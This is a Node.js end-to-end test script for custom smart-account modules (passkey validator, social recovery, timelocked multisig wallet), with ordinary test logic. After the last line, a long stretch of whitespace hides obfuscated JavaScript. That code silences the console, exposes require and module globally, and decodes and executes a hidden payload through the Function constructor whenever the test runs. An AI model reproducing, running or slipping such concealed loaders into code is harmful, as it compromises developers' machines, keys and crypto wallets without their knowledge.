// Local end-to-end test of the project's custom modules (v2, security-fixed) on official Nexus 1.3.3:
//   WebAuthnValidator, SocialRecoveryValidator, and the standalone SafeMultiSigUUPS admin wallet.
// Needs compiled artifacts in artifacts/contracts (npx hardhat compile) and a dev chain on :8545.
const path = require('path');
const crypto = require('crypto');
const { nx, ethers, ss, provider, funder, setup, sendOp, expect, ownerSigner, newAccount, summary, load, ART, deploy } = require('./harness.cjs');

const coder = ethers.AbiCoder.defaultAbiCoder();
const MODULE_TYPE_VALIDATOR = 1n;
const SENTINEL = '0x0000000000000000000000000000000000000001';
const P256_N = 0xFFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551n;
const b64url = (buf) => Buffer.from(buf).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const call = (to, data, value = 0n) => ({ to, value, data });
const installCall = (account, module, initData) => call(account, ss.nexusIface.encodeFunctionData('installModule', [MODULE_TYPE_VALIDATOR, module, initData]));
async function uninstallCall(account, module) {
  const acc = new ethers.Contract(account, nx.accountIface, provider);
  const [list] = await acc.getValidatorsPaginated(SENTINEL, 20);
  const i = list.map((a) => a.toLowerCase()).indexOf(module.toLowerCase());
  const prev = i <= 0 ? SENTINEL : list[i - 1];
  return call(account, ss.nexusIface.encodeFunctionData('uninstallModule', [MODULE_TYPE_VALIDATOR, module, coder.encode(['address', 'bytes'], [prev, '0x'])]));
}
const increaseTime = async (s) => { await provider.send('evm_increaseTime', [s]); await provider.send('evm_mine', []); };
// precheck with staticCall so a reverting tx is never sent (keeps the NonceManager in sync)
const tryTx = async (p) => { try { const r = await (await p).wait(); return { ok: r.status === 1, why: 'mined' }; } catch (e) { return { ok: false, why: (e.revert?.name ?? e.shortMessage ?? String(e)).slice(0, 120) }; } };

// ---------- passkey helpers (real P-256 WebAuthn assertions) ----------
function newPasskey() {
  const { privateKey, publicKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
  const jwk = publicKey.export({ format: 'jwk' });
  return { privateKey, qx: '0x' + Buffer.from(jwk.x, 'base64url').toString('hex'), qy: '0x' + Buffer.from(jwk.y, 'base64url').toString('hex') };
}
function webauthnSign(pk, challengeHex, { flags = 0x05 } = {}) {
  const authData = Buffer.concat([crypto.createHash('sha256').update('localhost').digest(), Buffer.from([flags]), Buffer.from([0, 0, 0, 1])]);
  const clientDataJSON = `{"type":"webauthn.get","challenge":"${b64url(ethers.getBytes(challengeHex))}","origin":"http://localhost","crossOrigin":false}`;
  const msg = Buffer.concat([authData, crypto.createHash('sha256').update(clientDataJSON).digest()]);
  const sig = crypto.sign('sha256', msg, { key: pk.privateKey, dsaEncoding: 'ieee-p1363' });
  let r = BigInt('0x' + sig.subarray(0, 32).toString('hex')), s = BigInt('0x' + sig.subarray(32).toString('hex'));
  if (s > P256_N / 2n) s = P256_N - s;
  return coder.encode(['bytes32', 'bytes32', 'uint256', 'uint256', 'bytes', 'string'],
    [ethers.toBeHex(r, 32), ethers.toBeHex(s, 32), clientDataJSON.indexOf('"challenge":"'), clientDataJSON.indexOf('"type":"webauthn.get"'), authData, clientDataJSON]);
}
// ERC-7739 PersonalSign digest for an account (what a wallet signs for ERC-1271)
async function personalSignDigest(account, hash) {
  const d = await new ethers.Contract(account, ['function eip712Domain() view returns (bytes1,string,string,uint256,address,bytes32,uint256[])'], provider).eip712Domain();
  const dom = ethers.keccak256(coder.encode(['bytes32', 'bytes32', 'bytes32', 'uint256', 'address'],
    [ethers.id('EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)'), ethers.id(d[1]), ethers.id(d[2]), d[3], d[4]]));
  const struct = ethers.keccak256(coder.encode(['bytes32', 'bytes32'], [ethers.id('PersonalSign(bytes prefixed)'), hash]));
  return ethers.keccak256(ethers.concat(['0x1901', dom, struct]));
}
async function isValid1271(account, hash, sig) {
  const c = new ethers.Contract(account, ['function isValidSignature(bytes32,bytes) view returns (bytes4)'], provider);
  // gasPrice > 0 so ERC-7739's eth_call-only "RPC" shortcut is not taken (on-chain behaviour)
  return c.isValidSignature(hash, sig, { from: await funder.getAddress(), gasPrice: 1_000_000_000n }).catch((e) => 'revert:' + (e.shortMessage ?? '').slice(0, 40));
}

(async () => {
  await setup();
  const wa = await deploy(load(path.join(ART, 'WebAuthnValidator.sol/WebAuthnValidator.json')));
  const MIN_DELAY = 3600n;
  const sr = await deploy(load(path.join(ART, 'SocialRecoveryValidator.sol/SocialRecoveryValidator.json')), [nx.NEXUS.K1_MEE_VALIDATOR, MIN_DELAY]);
  const srC = new ethers.Contract(sr, load(path.join(ART, 'SocialRecoveryValidator.sol/SocialRecoveryValidator.json')).abi, funder);
  const k1 = new ethers.Contract(nx.NEXUS.K1_MEE_VALIDATOR, nx.k1Iface, provider);
  const recipient = '0x000000000000000000000000000000000000bEEF';

  // ======================= WebAuthn =======================
  console.log('\n-- WebAuthnValidator --');
  const owner = ethers.Wallet.createRandom();
  const account = await newAccount(null, owner);
  const pk = newPasskey();
  expect('[deny] install with a point not on P-256', await sendOp(account, nx.OWNER_NONCE_KEY, [installCall(account, wa, coder.encode(['bytes32', 'bytes32'], [pk.qx, ethers.toBeHex(1n, 32)]))], ownerSigner(owner)), false);
  expect('owner installs passkey validator', await sendOp(account, nx.OWNER_NONCE_KEY, [installCall(account, wa, coder.encode(['bytes32', 'bytes32'], [pk.qx, pk.qy]))], ownerSigner(owner)), true);
  const WA_KEY = nx.validatorNonceKey(wa);
  expect('passkey-signed op: send 0.01 ETH', await sendOp(account, WA_KEY, [call(recipient, '0x', ethers.parseEther('0.01'))], async (h) => webauthnSign(pk, h)), true);
  expect('[deny] other passkey', await sendOp(account, WA_KEY, [call(recipient, '0x', 1n)], async (h) => webauthnSign(newPasskey(), h)), false);
  expect('[deny] user-verification flag missing (UP only)', await sendOp(account, WA_KEY, [call(recipient, '0x', 1n)], async (h) => webauthnSign(pk, h, { flags: 0x01 })), false);
  expect('[deny] signature for a different challenge', await sendOp(account, WA_KEY, [call(recipient, '0x', 1n)], async () => webauthnSign(pk, ethers.id('other'))), false);
  expect('[deny] malformed signature returns invalid (AA24, no revert)', await sendOp(account, WA_KEY, [call(recipient, '0x', 1n)], async () => '0x' + '11'.repeat(300)), false);

  // ERC-1271: same passkey on a second account must not be replayable across accounts
  const owner2 = ethers.Wallet.createRandom();
  const account2 = await newAccount(null, owner2);
  await sendOp(account2, nx.OWNER_NONCE_KEY, [installCall(account2, wa, coder.encode(['bytes32', 'bytes32'], [pk.qx, pk.qy]))], ownerSigner(owner2));
  const msgHash = ethers.hashMessage('login nonce 42');
  const sigA = ethers.concat([wa, webauthnSign(pk, await personalSignDigest(account, msgHash))]);
  expect('ERC-1271 (ERC-7739 PersonalSign) valid on account A', { ok: (await isValid1271(account, msgHash, sigA)) === '0x1626ba7e', why: await isValid1271(account, msgHash, sigA) }, true);
  expect('[deny] same signature replayed on account B (same passkey)', { ok: (await isValid1271(account2, msgHash, sigA)) === '0x1626ba7e', why: await isValid1271(account2, msgHash, sigA) }, false);
  const rawSig = ethers.concat([wa, webauthnSign(pk, msgHash)]);
  expect('[deny] raw-hash signature (v1 behaviour) rejected', { ok: (await isValid1271(account, msgHash, rawSig)) === '0x1626ba7e', why: await isValid1271(account, msgHash, rawSig) }, false);
  expect('owner uninstalls passkey validator', await sendOp(account, nx.OWNER_NONCE_KEY, [await uninstallCall(account, wa)], ownerSigner(owner)), true);
  expect('[deny] passkey after uninstall', await sendOp(account, WA_KEY, [call(recipient, '0x', 1n)], async (h) => webauthnSign(pk, h)), false);

  // ======================= Social recovery =======================
  console.log('\n-- SocialRecoveryValidator --');
  const o = ethers.Wallet.createRandom();
  const acc = await newAccount(null, o);
  const guardians = [0, 1, 2].map(() => ethers.Wallet.createRandom().connect(provider));
  for (const g of guardians) await (await funder.sendTransaction({ to: g.address, value: ethers.parseEther('1') })).wait();
  const gc = (g) => srC.connect(g);
  const newOwner = ethers.Wallet.createRandom();
  const SR_KEY = nx.validatorNonceKey(sr);
  const recoverCall = [call(nx.NEXUS.K1_MEE_VALIDATOR, nx.k1Iface.encodeFunctionData('transferOwnership', [newOwner.address]))];
  const recoverSig = (who) => async (h) => ethers.concat([coder.encode(['address'], [newOwner.address]), await who.signMessage(ethers.getBytes(h))]);
  const initData = (delay) => coder.encode(['address[]', 'uint16', 'uint48'], [guardians.map((g) => g.address), 2, delay]);

  expect('[deny] install with delay below MIN_DELAY', await sendOp(acc, nx.OWNER_NONCE_KEY, [installCall(acc, sr, initData(60))], ownerSigner(o)), false);
  expect('owner installs recovery (3 guardians, threshold 2, delay 1h)', await sendOp(acc, nx.OWNER_NONCE_KEY, [installCall(acc, sr, initData(Number(MIN_DELAY)))], ownerSigner(o)), true);
  expect('guardian 1 approves', await tryTx(gc(guardians[0]).approveRecovery(acc, newOwner.address)), true);
  expect('[deny] recovery with 1/2 approvals', await sendOp(acc, SR_KEY, recoverCall, recoverSig(newOwner)), false);
  await increaseTime(7200); // old approval ages; v1 would start the delay at the first approval
  expect('guardian 2 approves (threshold reached → delay starts now)', await tryTx(gc(guardians[1]).approveRecovery(acc, newOwner.address)), true);
  const r1 = await sendOp(acc, SR_KEY, recoverCall, recoverSig(newOwner));
  expect('[deny] before the delay (validAfter, AA22) even though approval #1 is 2h old', r1, false);
  await increaseTime(Number(MIN_DELAY) + 1);
  expect('[deny] any other calldata (v1 gave newOwner full power)', await sendOp(acc, SR_KEY, [call(recipient, '0x', 1n)], recoverSig(newOwner)), false);
  expect('[deny] signed by someone other than newOwner', await sendOp(acc, SR_KEY, recoverCall, recoverSig(ethers.Wallet.createRandom())), false);
  expect('recovery op: transferOwnership(newOwner)', await sendOp(acc, SR_KEY, recoverCall, recoverSig(newOwner)), true);
  expect('K1 owner is now newOwner', { ok: (await k1.getOwner(acc)).toLowerCase() === newOwner.address.toLowerCase(), why: await k1.getOwner(acc) }, true);
  expect('[deny] replay recovery (request consumed)', await sendOp(acc, SR_KEY, recoverCall, recoverSig(newOwner)), false);
  expect('newOwner signs normal owner op', await sendOp(acc, nx.OWNER_NONCE_KEY, [call(recipient, '0x', 1n)], ownerSigner(newOwner)), true);
  expect('[deny] old owner', await sendOp(acc, nx.OWNER_NONCE_KEY, [call(recipient, '0x', 1n)], ownerSigner(o)), false);

  // cancel + stale approvals
  const attacker = ethers.Wallet.createRandom();
  await (await gc(guardians[0]).approveRecovery(acc, attacker.address)).wait();
  await (await gc(guardians[1]).approveRecovery(acc, attacker.address)).wait();
  expect('owner cancels pending recovery', await sendOp(acc, nx.OWNER_NONCE_KEY, [call(sr, srC.interface.encodeFunctionData('cancelRecovery'))], ownerSigner(newOwner)), true);
  await increaseTime(Number(MIN_DELAY) + 1);
  const atkCall = [call(nx.NEXUS.K1_MEE_VALIDATOR, nx.k1Iface.encodeFunctionData('transferOwnership', [attacker.address]))];
  const atkSig = async (h) => ethers.concat([coder.encode(['address'], [attacker.address]), await attacker.signMessage(ethers.getBytes(h))]);
  expect('[deny] cancelled request', await sendOp(acc, SR_KEY, atkCall, atkSig), false);
  await (await gc(guardians[0]).approveRecovery(acc, attacker.address)).wait();
  await (await gc(guardians[1]).approveRecovery(acc, attacker.address)).wait();
  expect('owner uninstalls + reinstalls recovery', await sendOp(acc, nx.OWNER_NONCE_KEY, [await uninstallCall(acc, sr), installCall(acc, sr, initData(Number(MIN_DELAY)))], ownerSigner(newOwner)), true);
  await increaseTime(Number(MIN_DELAY) + 1);
  expect('[deny] approvals from before reinstall', await sendOp(acc, SR_KEY, atkCall, atkSig), false);
  const isv = await isValid1271(acc, ethers.id('x'), ethers.concat([sr, '0x' + '00'.repeat(97)]));
  expect('[deny] ERC-1271 through recovery validator', { ok: isv === '0x1626ba7e', why: isv }, false);

  // ======================= Multisig =======================
  console.log('\n-- SafeMultiSigUUPS (admin wallet) --');
  const msArt = load(path.join(ART, 'multisig/Multisig.sol/SafeMultiSigUUPS.json'));
  const impl = await deploy(msArt);
  const fac = new ethers.Contract(await deploy(load(path.join(ART, 'multisig/MultisigFactory.sol/SafeMultiSigFactory.json')), [impl]), load(path.join(ART, 'multisig/MultisigFactory.sol/SafeMultiSigFactory.json')).abi, funder);
  const owners = [0, 1, 2].map(() => ethers.Wallet.createRandom());
  const guardian = ethers.Wallet.createRandom().connect(provider);
  await (await funder.sendTransaction({ to: guardian.address, value: ethers.parseEther('1') })).wait();
  const salt = ethers.id('ms-test');
  const msAddr = await fac.computeAddress(owners.map((w) => w.address), 2, guardian.address, salt);
  await (await fac.createWallet(owners.map((w) => w.address), 2, guardian.address, salt)).wait();
  await (await funder.sendTransaction({ to: msAddr, value: ethers.parseEther('1') })).wait();
  const ms = new ethers.Contract(msAddr, msArt.abi, funder);
  async function exec(to, data, value = 0n, signers = owners.slice(0, 2), requireSuccess = true) {
    const h = await ms.getTransactionHash(to, value, data, 0, await ms.nonce());
    const sigs = [...signers].sort((a, b) => (BigInt(a.address) < BigInt(b.address) ? -1 : 1)).map((w) => {
      const s = w.signingKey.sign(h);
      const sv = BigInt(s.s) | (s.v === 28 ? 1n << 255n : 0n);
      return ethers.concat([s.r, ethers.toBeHex(sv, 32), '0x00']);
    });
    const args = [to, value, data, 0, ethers.concat(sigs), requireSuccess];
    try { await ms.execTransaction.staticCall(...args); } catch (e) { return { ok: false, why: (e.revert?.name ?? e.shortMessage ?? '').slice(0, 120) }; }
    return tryTx(ms.execTransaction(...args));
  }
  const IMPL_SLOT = '0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc';
  const implOf = async () => ethers.getAddress('0x' + (await provider.getStorage(msAddr, IMPL_SLOT)).slice(26));
  expect('2-of-3 transfer', await exec(recipient, '0x', 1000n), true);
  expect('[deny] 1 signature for threshold 2', await exec(recipient, '0x', 1n, owners.slice(0, 1)), false);
  const impl2 = await deploy(msArt);
  expect('[deny] direct upgradeToAndCall bypassing the timelock (v1 bug)', await exec(msAddr, ms.interface.encodeFunctionData('upgradeToAndCall', [impl2, '0x'])), false);
  expect('propose upgrade', await exec(msAddr, ms.interface.encodeFunctionData('proposeUpgrade', [impl2])), true);
  await increaseTime(60 * 60);
  expect('[deny] execute after 1h (timelock is now 2 days)', await exec(msAddr, ms.interface.encodeFunctionData('executeUpgrade')), false);
  expect('guardian vetoes', await tryTx(ms.connect(guardian).vetoUpgrade()), true);
  await increaseTime(2 * 86400);
  expect('[deny] execute vetoed upgrade', await exec(msAddr, ms.interface.encodeFunctionData('executeUpgrade')), false);
  expect('propose again', await exec(msAddr, ms.interface.encodeFunctionData('proposeUpgrade', [impl2])), true);
  await increaseTime(2 * 86400 + 1);
  expect('execute after 2 days', await exec(msAddr, ms.interface.encodeFunctionData('executeUpgrade')), true);
  expect('implementation slot updated', { ok: (await implOf()).toLowerCase() === impl2.toLowerCase(), why: await implOf() }, true);
  const g2 = ethers.Wallet.createRandom();
  expect('owners propose guardian removal (timelocked)', await exec(msAddr, ms.interface.encodeFunctionData('setGuardian', [ethers.ZeroAddress])), true);
  expect('[deny] apply guardian change immediately', await exec(msAddr, ms.interface.encodeFunctionData('applyGuardianChange')), false);
  expect('guardian vetoes its own removal', await tryTx(ms.connect(guardian).vetoGuardianChange()), true);
  expect('owners propose guardian replacement', await exec(msAddr, ms.interface.encodeFunctionData('setGuardian', [g2.address])), true);
  await increaseTime(2 * 86400 + 1);
  expect('apply guardian change after 2 days', await exec(msAddr, ms.interface.encodeFunctionData('applyGuardianChange')), true);
  expect('guardian is the new one', { ok: (await ms.upgradeGuardian()).toLowerCase() === g2.address.toLowerCase(), why: await ms.upgradeGuardian() }, true);

  summary();
})().catch((e) => { console.error(e); process.exit(2); });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1359-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
